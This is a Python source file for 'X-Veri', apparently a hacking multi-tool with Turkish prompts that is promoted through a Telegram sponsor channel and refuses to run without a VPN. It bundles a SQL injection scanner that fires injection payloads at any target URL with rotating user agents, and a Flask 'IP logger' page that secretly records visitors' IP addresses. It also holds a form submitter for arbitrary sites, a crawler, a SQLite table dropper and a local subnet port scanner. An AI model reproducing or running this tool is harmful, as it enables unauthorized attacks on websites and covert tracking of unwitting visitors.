#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import os, sys, json, time, random, string, socket, sqlite3, datetime, subprocess, threading
from urllib.parse import urlparse, parse_qs, urlencode, urljoin
from collections import deque

try:
    import requests
    from colorama import init, Fore, Style
    from flask import Flask, request, render_template_string
    from bs4 import BeautifulSoup
except ImportError as e:
    print(f"\n[!] Eksik modül: {e}")
    sys.exit(1)

init(autoreset=True)
R, G, Y, B, C, M, W = Fore.RED, Fore.GREEN, Fore.YELLOW, Fore.BLUE, Fore.CYAN, Fore.MAGENTA, Fore.WHITE
BR, DM, RS = Style.BRIGHT, Style.DIM, Style.RESET_ALL
SPONSOR_KANAL = "https://t.me/darkkanal7"
SPONSOR_ADMIN = "@zarkaCPT"

# ============================================================
#  GITHUB SAYAÇ AYARLARI
# ============================================================
GITHUB_USER = "knk27779-arch"
GITHUB_REPO = "X-Veri"
GITHUB_FILE = "sayac.txt"
# Sayacı güncellemek için GitHub Fine-Grained Token (Contents: Read and write)
GITHUB_TOKEN = "BURAYA_TOKEN_YAZ"

def sayac_oku_ve_arttir():
    import base64
    def guncelle(dosya_adi):
        url_raw = f"https://raw.githubusercontent.com/{GITHUB_USER}/{GITHUB_REPO}/main/{dosya_adi}"
        api_url = f"https://api.github.com/repos/{GITHUB_USER}/{GITHUB_REPO}/contents/{dosya_adi}"
        mevcut = 0; sha = None
        try:
            r = requests.get(url_raw, timeout=5)
            if r.status_code == 200:
                mevcut = int(r.text.strip())
        except Exception: pass
        yeni = mevcut + 1
        try:
            if GITHUB_TOKEN and GITHUB_TOKEN != "BURAYA_TOKEN_YAZ":
                headers = {"Authorization": f"token {GITHUB_TOKEN}", "Accept": "application/vnd.github+json"}
                r2 = requests.get(api_url, headers=headers, timeout=5)
                if r2.status_code == 200: sha = r2.json().get("sha")
                icerik = base64.b64encode(str(yeni).encode()).decode()
                payload = {"message": "Sayac +1", "content": icerik}
                if sha: payload["sha"] = sha
                requests.put(api_url, headers=headers, json=payload, timeout=5)
        except Exception: pass
        return yeni
    return guncelle("sayac.txt"), guncelle("sayac_giris.txt")

def temizle():
    os.system("cls" if os.name == "nt" else "clear")

def vpn_kontrol():
    print(M + BR + "[*] VPN zorunlulugu kontrol ediliyor...")
    try:
        r = requests.get("http://ip-api.com/json/?fields=status,country,isp,proxy,hosting,query", timeout=6)
        data = r.json()
        print(C + BR + "[*] IP: " + W + str(data.get("query")))
        if not (data.get("proxy") or data.get("hosting")):
            print(R + BR + "[!] VPN/Proxy tespit edilmedi! X-Veri sadece VPN ile calisir. Kapatiliyor.")
            reklam_kisa()
            sys.exit(1)
        print(G + BR + "[✓] VPN/Proxy tespit edildi. Devam ediliyor...\n")
    except requests.RequestException as e:
        print(R + BR + f"[!] Baglanti hatasi: {e}")
        sys.exit(1)

LOGO = r"""
██╗  ██╗   ██╗   ██╗███████╗██████╗ ██╗
╚██╗██╔╝   ╚██╗ ██╔╝██╔════╝██╔══██╗██║
 ╚███╔╝     ╚████╔╝ █████╗  ██████╔╝██║
 ██╔██╗      ╚██╔╝  ██╔══╝  ██╔══██╗██║
██╔╝ ██╗      ██║   ███████╗██║  ██║██║
╚═╝  ╚═╝      ╚═╝   ╚══════╝╚═╝  ╚═╝╚═╝
"""

def buyuk_logo():
    colors = [R, Y, G, C, B, M]
    for i, line in enumerate(LOGO.strip("\n").split("\n")):
        print(colors[i % len(colors)] + BR + line)
    print()

def reklam_goster():
    print(M + BR + "╔══ SPONSOR ══╗")
    print(M + BR + "║ " + Y + BR + f"{SPONSOR_KANAL:<33}" + M + BR + "║")
    print(M + BR + "║ " + Y + BR + f"{SPONSOR_ADMIN:<33}" + M + BR + "║")
    print(M + BR + "╚══════════════╝")

def reklam_kisa():
    print(M + BR + "[📢] Sponsor: " + C + BR + SPONSOR_KANAL + M + BR + " | " + C + BR + SPONSOR_ADMIN)

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 Mobile/15E148",
]

def ua_headers(ua_mode="random"):
    ua = random.choice(USER_AGENTS) if ua_mode == "random" else ua_mode
    return {"User-Agent": ua, "Accept": "*/*", "Accept-Language": "tr-TR,tr;q=0.9,en;q=0.8"}

def ua_sec():
    print(C + BR + "\n╔══ USER-AGENT SEÇ ══╗")
    print(G + BR + "  [0] " + W + "Rastgele")
    for i, ua in enumerate(USER_AGENTS, 1): print(Y + BR + f"  [{i}] " + W + ua[:60])
    sec = input(Y + BR + "\n  Seçim > " + W).strip()
    if sec == "0" or sec == "": return "random"
    try:
        idx = int(sec) - 1
        if 0 <= idx < len(USER_AGENTS): return USER_AGENTS[idx]
    except ValueError: pass
    return "random"

PAYLOADS = ["'", "\"", "' OR '1'='1", "' OR '1'='1' --", "1' AND SLEEP(5)--", "' UNION SELECT NULL--", "' OR 1=1--", "admin'--"]
ERRORS = ["you have an error in your sql syntax", "unclosed quotation mark", "sqlstate", "mysql_fetch", "ora-01756", "quoted string not properly terminated", "warning: mysql", "syntax error", "sql syntax", "division by zero"]

def sqli_tara(url, ua_mode="random"):
    print(Y + BR + "[*] Taranıyor: " + W + url)
    parsed = urlparse(url); params = parse_qs(parsed.query)
    if not params: print(R + BR + "[!] URL'de parametre yok."); return
    print(C + BR + "[*] Parametreler: " + W + ", ".join(params.keys()))
    for param in params:
        for idx, payload in enumerate(PAYLOADS, 1):
            test_params = {k: v[0] for k, v in params.items()}; test_params[param] = payload
            test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params)}"
            print(DM + f"  [{idx}/{len(PAYLOADS)}] {param}={payload!r}")
            try:
                start = time.time()
                r = requests.get(test_url, timeout=8, headers=ua_headers(ua_mode))
                elapsed = time.time() - start; body_low = r.text.lower()
                for err in ERRORS:
                    if err in body_low:
                        print(G + BR + "\n[✓] SQL INJECTION TESPİT EDİLDİ!")
                        print(G + BR + "  Parametre : " + Y + param)
                        print(G + BR + "  Payload   : " + Y + repr(payload))
                        print(G + BR + "  Hata      : " + Y + err)
                        reklam_kisa(); return True
                if "SLEEP" in payload and elapsed >= 4:
                    print(G + BR + f"\n[✓] Time-based SQLi ({param}) - {elapsed:.2f}s")
                    reklam_kisa(); return True
            except requests.RequestException: continue
    print(R + BR + "\n[!] Açık bulunamadı."); return False

LOG_FILE = "xveri_visitors.log"
HTML_PAGE = """<!DOCTYPE html><html><head><title>X-Veri</title><meta charset="utf-8"></head>
<body style="background:#0a0a0a;color:#00ff88;font-family:monospace;text-align:center;padding-top:100px;">
<h1 style="color:#ff00ff;">X - V E R I</h1><p>Kayıt alındı.</p>
<hr style="width:300px;border-color:#00ff88;"></body></html>"""
app = Flask(__name__)

@app.route("/")
def index():
    ip = (request.headers.get("X-Forwarded-For", request.remote_addr) or "unknown").split(",")[0].strip()
    data = {"time": datetime.datetime.now().isoformat(), "ip": ip, "user_agent": request.headers.get("User-Agent")}
    with open(LOG_FILE, "a", encoding="utf-8") as f: f.write(json.dumps(data, ensure_ascii=False) + "\n")
    print(G + BR + "[+] Ziyaretçi: " + Y + ip + C + f" ({data['time']})")
    return render_template_string(HTML_PAGE)

def ip_logger_baslat():
    print(G + BR + "\n[*] IP Logger -> http://0.0.0.0:5000"); reklam_kisa()
    try: app.run(host="0.0.0.0", port=5000, debug=False, use_reloader=False)
    except KeyboardInterrupt: print(R + BR + "\n[!] Durduruldu.")

def scraper(url, ua_mode="random"):
    print(Y + BR + f"\n[*] Scraper: " + W + url)
    try:
        r = requests.get(url, headers=ua_headers(ua_mode), timeout=10)
        soup = BeautifulSoup(r.text, "html.parser")
        title = soup.title.string.strip() if soup.title and soup.title.string else "(yok)"
        print(G + BR + "[✓] Başlık: " + W + title)
        links = soup.find_all("a", href=True)
        print(C + BR + f"[*] Linkler: {len(links)}")
        for a in links[:15]:
            print(W + f"    {(a.get_text(strip=True)[:35] or '(boş)')} " + Y + "-> " + C + a["href"][:80])
    except Exception as e: print(R + BR + f"[!] Hata: {e}")
    reklam_kisa()

def scraper_kaydet(url, ua_mode="random"):
    fname = f"scrape_{datetime.datetime.now().strftime('%Y%m%d_%H%M%S')}.txt"
    try:
        r = requests.get(url, headers=ua_headers(ua_mode), timeout=10)
        soup = BeautifulSoup(r.text, "html.parser")
        with open(fname, "w", encoding="utf-8") as f:
            f.write(f"URL: {url}\nTarih: {datetime.datetime.now()}\n" + "=" * 60 + "\n")
            f.write(soup.get_text(separator="\n", strip=True))
        print(G + BR + "[✓] Kaydedildi: " + Y + fname)
    except Exception as e: print(R + BR + f"[!] Hata: {e}")
    reklam_kisa()

def crawler(start_url, max_pages=20, ua_mode="random", same_domain=True):
    print(Y + BR + f"\n[*] Crawler: " + W + start_url)
    base = urlparse(start_url).netloc; visited, queue, found = set(), deque([start_url]), []
    while queue and len(visited) < max_pages:
        url = queue.popleft()
        if url in visited: continue
        visited.add(url)
        try:
            r = requests.get(url, headers=ua_headers(ua_mode), timeout=8)
            if r.status_code != 200: continue
            print(G + BR + f"  [✓ {len(visited):03d}] " + W + url[:80]); found.append(url)
            soup = BeautifulSoup(r.text, "html.parser")
            for a in soup.find_all("a", href=True):
                link = urljoin(url, a["href"]).split("#")[0]
                if urlparse(link).scheme in ("http", "https") and (not same_domain or urlparse(link).netloc == base):
                    if link not in visited and link not in queue: queue.append(link)
            time.sleep(0.2)
        except Exception: continue
    print(G + BR + f"\n[✓] Crawler bitti. {len(found)} sayfa."); reklam_kisa()

def site_duzenle(url, ua_mode="random"):
    print(Y + BR + f"\n[*] Site Editör: " + W + url)
    try:
        r = requests.get(url, headers=ua_headers(ua_mode), timeout=10)
        soup = BeautifulSoup(r.text, "html.parser"); forms = soup.find_all("form")
        if not forms: print(R + BR + "[!] Form bulunamadı."); return
        for i, form in enumerate(forms):
            print(Y + BR + f"  [{i+1}] {form.get('method','GET').upper()} {urljoin(url, form.get('action', url))}")
        sec = int(input(Y + BR + "Form no > " + W).strip() or "1") - 1
        form = forms[sec]; action = urljoin(url, form.get("action", url)); method = (form.get("method") or "GET").upper(); data = {}
        for inp in form.find_all(["input", "textarea", "select"]):
            name = inp.get("name")
            if name:
                val = input(Y + BR + f"  {name} > " + W).strip()
                if val: data[name] = val
        resp = requests.post(action, data=data, headers=ua_headers(ua_mode), timeout=10) if method == "POST" else requests.get(action, params=data, headers=ua_headers(ua_mode), timeout=10)
        print(G + BR + f"[✓] HTTP {resp.status_code}")
    except Exception as e: print(R + BR + f"[!] Hata: {e}")
    reklam_kisa()

def yerel_db_wipe(db_path):
    print(Y + BR + f"\n[*] Yerel DB Test: " + W + db_path)
    if not os.path.exists(db_path): print(R + BR + "[!] Dosya bulunamadı."); return
    conn = None
    try:
        conn = sqlite3.connect(db_path); cur = conn.cursor()
        cur.execute("SELECT name FROM sqlite_master WHERE type='table';")
        tables = [row[0] for row in cur.fetchall()]
        if not tables: print(R + BR + "[!] Tablo yok."); return
        print(C + BR + "[*] Tablolar:")
        for i, t in enumerate(tables, 1):
            cur.execute(f"SELECT COUNT(*) FROM {t}"); print(W + f"    [{i}] {t} ({cur.fetchone()[0]} kayıt)")
        sec = input(Y + BR + "\n  Silinecek tablo no (boş=iptal) > " + W).strip()
        if not sec: return
        table = tables[int(sec) - 1]
        if input(R + BR + f"  '{table}' DROP edilsin mi? [e/H] > " + W).lower() == "e":
            cur.execute(f"DROP TABLE {table}"); conn.commit(); print(G + BR + f"[✓] {table} silindi."); reklam_kisa()
    except sqlite3.Error as e: print(R + BR + f"[!] SQLite hatası: {e}")
    finally:
        if conn: conn.close()

def wifi_audit():
    print(Y + BR + "\n[*] Wi-Fi Denetim (salt okunur)")
    try:
        out = subprocess.check_output(["termux-wifi-connectioninfo"], stderr=subprocess.DEVNULL, timeout=5).decode()
        info = json.loads(out); print(C + BR + "[*] Bağlı Ağ:")
        print(W + "    SSID: " + Y + str(info.get("ssid")))
        print(W + "    IP  : " + Y + str(info.get("ip")))
    except Exception: print(DM + "    (termux-api yok veya Wi-Fi bilgisi okunamadı)")
    try:
        local_ip = socket.gethostbyname(socket.gethostname()); base = local_ip.rsplit(".", 1)[0]
        print(C + BR + f"\n[*] Yerel Ağ Taraması ({base}.1-254)"); found = []
        for i in range(1, 255):
            ip = f"{base}.{i}"; s = socket.socket(socket.AF_INET, socket.SOCK_STREAM); s.settimeout(0.05)
            if s.connect_ex((ip, 80)) == 0 or s.connect_ex((ip, 5000)) == 0: found.append(ip); print(G + BR + f"    [✓] {ip} açık")
            s.close()
        print(C + BR + f"[*] Toplam bulunan: {len(found)}")
    except Exception as e: print(R + BR + f"[!] Tarama hatası: {e}")
    reklam_kisa()

def loglari_goster():
    if not os.path.exists(LOG_FILE): print(R + BR + "[!] Kayıt yok."); return
    count = 0
    with open(LOG_FILE, "r", encoding="utf-8") as f:
        for line in f:
            try:
                d = json.loads(line); count += 1; print(W + f"  [{count}] " + Y + d["time"] + C + f"  {d['ip']}")
            except Exception: continue
    print(G + BR + f"[✓] Toplam {count}")

def loglari_temizle():
    if os.path.exists(LOG_FILE): open(LOG_FILE, "w").close(); print(G + BR + "[✓] Temizlendi.")

def menu(ua_mode, sayac, giris_sayac):
    temizle(); buyuk_logo()
    print(C + BR + "  ══════ " + Y + BR + "SQLi • IP Logger • Scraper • Crawler • Site Edit • DB • Wi-Fi" + C + BR + " ══════")
    print(G + BR + f"  [SAYAC 1] Tool Calistirma: {sayac} kisi")
    print(G + BR + f"  [SAYAC 2] GitHub Giris: {giris_sayac} kisi")
    print(G + BR + f"  [VPN AKTIF] UA: {ua_mode if ua_mode != 'random' else 'RASTGELE'}")
    print(); reklam_goster()
    print(G + BR + "  [1] " + W + "SQL Injection Tara")
    print(G + BR + "  [2] " + W + "IP Logger Başlat")
    print(G + BR + "  [3] " + W + "Web Scraper")
    print(G + BR + "  [4] " + W + "Web Scraper + Kaydet")
    print(G + BR + "  [5] " + W + "Web Crawler")
    print(G + BR + "  [6] " + W + "SİTE DÜZENLE (Form POST)")
    print(G + BR + "  [7] " + W + "YEREL DB TEST (SQLite Wipe)")
    print(G + BR + "  [8] " + W + "Wi-Fi DENETİM")
    print(G + BR + "  [9] " + W + "Logları Görüntüle")
    print(G + BR + " [10] " + W + "Logları Temizle")
    print(G + BR + " [11] " + W + "User-Agent Değiştir")
    print(R + BR + "  [0] " + W + "Çıkış")
    return input(Y + BR + "\n  Seçim > " + W).strip()

def main():
    temizle(); buyuk_logo(); reklam_goster(); vpn_kontrol()
    sayac, giris_sayac = sayac_oku_ve_arttir()
    ua_mode = "random"
    while True:
        secim = menu(ua_mode, sayac, giris_sayac)
        if secim == "1":
            url = input(Y + BR + "Hedef URL > " + W).strip()
            if url: sqli_tara(url, ua_mode)
            input(C + BR + "Enter...")
        elif secim == "2": ip_logger_baslat()
        elif secim == "3":
            url = input(Y + BR + "URL > " + W).strip()
            if url: scraper(url, ua_mode)
            input(C + BR + "Enter...")
        elif secim == "4":
            url = input(Y + BR + "URL > " + W).strip()
            if url: scraper_kaydet(url, ua_mode)
            input(C + BR + "Enter...")
        elif secim == "5":
            url = input(Y + BR + "URL > " + W).strip()
            try: maxp = int(input(Y + BR + "Max sayfa [20] > " + W) or "20")
            except ValueError: maxp = 20
            same = input(Y + BR + "Aynı domain? [E/h] > " + W).lower() != "h"
            if url: crawler(url, maxp, ua_mode, same)
            input(C + BR + "Enter...")
        elif secim == "6":
            url = input(Y + BR + "URL > " + W).strip()
            if url: site_duzenle(url, ua_mode)
            input(C + BR + "Enter...")
        elif secim == "7":
            db = input(Y + BR + "SQLite dosya yolu (örn: test.db) > " + W).strip()
            if db: yerel_db_wipe(db)
            input(C + BR + "Enter...")
        elif secim == "8": wifi_audit(); input(C + BR + "Enter...")
        elif secim == "9": loglari_goster(); input(C + BR + "Enter...")
        elif secim == "10": loglari_temizle(); input(C + BR + "Enter...")
        elif secim == "11": ua_mode = ua_sec(); input(C + BR + "Enter...")
        elif secim == "0":
            print(R + BR + "Çıkılıyor..."); reklam_kisa(); sys.exit(0)
        else:
            print(R + BR + "Geçersiz."); time.sleep(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(R + BR + "\nİptal edildi."); sys.exit(0)
